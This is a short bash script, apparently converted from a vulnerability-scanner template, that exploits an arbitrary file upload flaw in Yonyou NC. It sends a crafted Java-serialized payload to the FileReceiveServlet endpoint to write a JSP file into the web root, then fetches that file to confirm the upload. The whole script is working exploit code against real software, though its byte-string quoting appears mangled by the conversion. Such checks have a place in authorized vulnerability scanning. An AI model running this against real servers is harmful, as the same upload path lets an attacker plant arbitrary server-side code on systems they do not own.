#!/bin/bash
# Converted from pocs\yonyou-nc-arbitrary-file-upload.yml

r1=$(( $RANDOM % (20000 - 10000) + 10000 ))
r2=$(( $RANDOM % (2000000000 - 1000000000) + 1000000000 ))
r3="b"\xac\xed\x00\x05sr\x00\x11java.util.HashMap\x05\a\xda\xc1\xc3\x16`\xd1\x03\x00\x02F\x00\nloadFactorI\x00\tthresholdxp?@\x00\x00\x00\x00\x00\fw\b\x00\x00\x00\x10\x00\x00\x00\x02t\x00\tFILE_NAMEt\x00\t""
r4="b".jspt\x00\x10TARGET_FILE_PATHt\x00\x10./webapps/nc_webx""

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe POST "$1/servlet/FileReceiveServlet" "Content-Type:multipart/form-data;" "$r3$r1$r4<%out.print(\"$r2\");new java.io.File(application.getRealPath(request.getServletPath())).delete();%>"

echo "Using ./bin/httpie.exe to run rule r1..."
./bin/httpie.exe GET "$1/$r1.jsp" "Content-Type:application/x-www-form-urlencoded"
